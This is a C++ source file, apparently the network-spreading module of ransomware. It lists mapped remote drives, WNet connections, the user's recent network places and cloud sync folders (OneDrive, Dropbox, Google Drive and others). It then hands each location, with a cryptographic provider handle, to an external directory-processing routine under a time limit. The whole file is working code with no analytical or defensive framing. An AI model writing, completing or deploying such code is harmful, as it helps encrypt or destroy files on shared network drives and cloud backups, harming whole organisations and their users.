#include "netscan.h"
#include <shlwapi.h>
#include <shlobj.h>

#pragma comment(lib, "shlwapi.lib")
#pragma comment(lib, "mpr.lib")
#pragma comment(lib, "shell32.lib")

extern void ProcessDirectory(const wchar_t* path, HCRYPTPROV hProv);

namespace NetScan {

    // Config
    const ULONGLONG MIN_FREE_SPACE = 10485760;  // 10MB minimum
    const DWORD MAX_SCAN_TIME = 20000;          // 20 seconds max
    const DWORD MAX_NETWORK_LOCATIONS = 10;     // Limit processing

    struct NetworkPath {
        wchar_t path[MAX_PATH];
        BOOL valid;
    };

    BOOL IsValidNetworkLocation(const wchar_t* path) {
        if (!path || !*path) return FALSE;

        DWORD attrs = GetFileAttributesW(path);
        if (attrs == INVALID_FILE_ATTRIBUTES) {
            return FALSE;
        }

        if (!(attrs & FILE_ATTRIBUTE_DIRECTORY)) {
            return FALSE;
        }

        ULARGE_INTEGER freeBytesAvailable;
        if (!GetDiskFreeSpaceExW(path, &freeBytesAvailable, NULL, NULL)) {
            return FALSE;
        }

        if (freeBytesAvailable.QuadPart < MIN_FREE_SPACE) {
            return FALSE;
        }

        return TRUE;
    }

    // Method 1: Scan already-mounted network drives
    DWORD GetMountedNetworkDrives(NetworkPath* locations, DWORD maxLocations) {
        DWORD count = 0;
        DWORD drivesMask = GetLogicalDrives();

        for (DWORD i = 0; i < 26 && count < maxLocations; i++) {
            if (drivesMask & (1 << i)) {
                wchar_t drivePath[4] = { (wchar_t)(L'A' + i), L':', L'\\', L'\0' };

                UINT driveType = GetDriveTypeW(drivePath);
                if (driveType == DRIVE_REMOTE) {
                    if (IsValidNetworkLocation(drivePath)) {
                        wcscpy_s(locations[count].path, MAX_PATH, drivePath);
                        locations[count].valid = TRUE;
                        count++;
                    }
                }
            }
        }

        return count;
    }

    // Method 2: Enumerate using WNet API
    DWORD GetWNetConnections(NetworkPath* locations, DWORD maxLocations) {
        DWORD count = 0;

        HANDLE hEnum = NULL;
        DWORD result = WNetOpenEnumW(RESOURCE_CONNECTED, RESOURCETYPE_DISK,
            0, NULL, &hEnum);

        if (result != NO_ERROR) {
            return 0;
        }

        DWORD bufferSize = 16384;
        LPNETRESOURCEW buffer = (LPNETRESOURCEW)HeapAlloc(GetProcessHeap(),
            HEAP_ZERO_MEMORY, bufferSize);

        if (!buffer) {
            WNetCloseEnum(hEnum);
            return 0;
        }

        DWORD entryCount = 0xFFFFFFFF;
        DWORD size = bufferSize;

        result = WNetEnumResourceW(hEnum, &entryCount, buffer, &size);

        if (result == NO_ERROR) {
            for (DWORD i = 0; i < entryCount && count < maxLocations; i++) {
                if (buffer[i].lpRemoteName && buffer[i].lpRemoteName[0]) {
                    if (IsValidNetworkLocation(buffer[i].lpRemoteName)) {
                        wcscpy_s(locations[count].path, MAX_PATH,
                            buffer[i].lpRemoteName);
                        locations[count].valid = TRUE;
                        count++;
                    }
                }

                if (buffer[i].lpLocalName && buffer[i].lpLocalName[0] &&
                    count < maxLocations) {
                    if (IsValidNetworkLocation(buffer[i].lpLocalName)) {
                        wcscpy_s(locations[count].path, MAX_PATH,
                            buffer[i].lpLocalName);
                        locations[count].valid = TRUE;
                        count++;
                    }
                }
            }
        }

        HeapFree(GetProcessHeap(), 0, buffer);
        WNetCloseEnum(hEnum);

        return count;
    }

    // Method 3: Check user's recent network locations
    DWORD GetRecentNetworkLocations(NetworkPath* locations, DWORD maxLocations) {
        DWORD count = 0;

        wchar_t nethoodPath[MAX_PATH];
        if (SHGetFolderPathW(NULL, CSIDL_NETHOOD, NULL, 0, nethoodPath) != S_OK) {
            return 0;
        }

        wchar_t searchPath[MAX_PATH];
        wcscpy_s(searchPath, MAX_PATH, nethoodPath);
        wcscat_s(searchPath, MAX_PATH, L"\\*");

        WIN32_FIND_DATAW findData;
        HANDLE hFind = FindFirstFileW(searchPath, &findData);

        if (hFind == INVALID_HANDLE_VALUE) {
            return 0;
        }

        do {
            if (wcscmp(findData.cFileName, L".") == 0 ||
                wcscmp(findData.cFileName, L"..") == 0) {
                continue;
            }

            if (findData.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
                wchar_t fullPath[MAX_PATH];
                wcscpy_s(fullPath, MAX_PATH, nethoodPath);
                wcscat_s(fullPath, MAX_PATH, L"\\");
                wcscat_s(fullPath, MAX_PATH, findData.cFileName);

                if (IsValidNetworkLocation(fullPath)) {
                    wcscpy_s(locations[count].path, MAX_PATH, fullPath);
                    locations[count].valid = TRUE;
                    count++;

                    if (count >= maxLocations) break;
                }
            }
        } while (FindNextFileW(hFind, &findData));

        FindClose(hFind);
        return count;
    }

    // Method 4: Check cloud sync folders
    DWORD GetCloudSyncFolders(NetworkPath* locations, DWORD maxLocations) {
        DWORD count = 0;

        wchar_t userProfile[MAX_PATH];
        if (!GetEnvironmentVariableW(L"USERPROFILE", userProfile, MAX_PATH)) {
            return 0;
        }

        const wchar_t* cloudPaths[] = {
            L"\\OneDrive",
            L"\\Dropbox",
            L"\\Google Drive",
            L"\\Box Sync",
            L"\\iCloud Drive"
        };

        for (int i = 0; i < 5 && count < maxLocations; i++) {
            wchar_t cloudPath[MAX_PATH];
            wcscpy_s(cloudPath, MAX_PATH, userProfile);
            wcscat_s(cloudPath, MAX_PATH, cloudPaths[i]);

            if (IsValidNetworkLocation(cloudPath)) {
                wcscpy_s(locations[count].path, MAX_PATH, cloudPath);
                locations[count].valid = TRUE;
                count++;
            }
        }

        return count;
    }

    // Remove duplicates from network path list
    void RemoveDuplicates(NetworkPath* locations, DWORD* count) {
        for (DWORD i = 0; i < *count; i++) {
            if (!locations[i].valid) continue;

            for (DWORD j = i + 1; j < *count; j++) {
                if (!locations[j].valid) continue;

                if (_wcsicmp(locations[i].path, locations[j].path) == 0) {
                    locations[j].valid = FALSE;
                }
            }
        }

        DWORD writeIdx = 0;
        for (DWORD i = 0; i < *count; i++) {
            if (locations[i].valid) {
                if (i != writeIdx) {
                    wcscpy_s(locations[writeIdx].path, MAX_PATH, locations[i].path);
                    locations[writeIdx].valid = TRUE;
                }
                writeIdx++;
            }
        }
        *count = writeIdx;
    }

    // Process connected network drives
    void ProcessConnectedNetworkDrives(HCRYPTPROV hProv) {
        DWORD startTime = GetTickCount();

        NetworkPath* locations = (NetworkPath*)HeapAlloc(GetProcessHeap(),
            HEAP_ZERO_MEMORY,
            sizeof(NetworkPath) * MAX_NETWORK_LOCATIONS);

        if (!locations) {
            return;
        }

        DWORD totalCount = 0;

        DWORD count1 = GetMountedNetworkDrives(locations + totalCount,
            MAX_NETWORK_LOCATIONS - totalCount);
        totalCount += count1;

        if (totalCount < MAX_NETWORK_LOCATIONS) {
            DWORD count2 = GetWNetConnections(locations + totalCount,
                MAX_NETWORK_LOCATIONS - totalCount);
            totalCount += count2;
        }

        if (totalCount < MAX_NETWORK_LOCATIONS) {
            DWORD count3 = GetRecentNetworkLocations(locations + totalCount,
                MAX_NETWORK_LOCATIONS - totalCount);
            totalCount += count3;
        }

        if (totalCount < MAX_NETWORK_LOCATIONS) {
            DWORD count4 = GetCloudSyncFolders(locations + totalCount,
                MAX_NETWORK_LOCATIONS - totalCount);
            totalCount += count4;
        }

        RemoveDuplicates(locations, &totalCount);

        for (DWORD i = 0; i < totalCount; i++) {
            if (GetTickCount() - startTime > MAX_SCAN_TIME) {
                break;
            }

            if (!locations[i].valid) continue;

            ProcessDirectory(locations[i].path, hProv);

            Sleep(100);
        }

        HeapFree(GetProcessHeap(), 0, locations);
    }

} 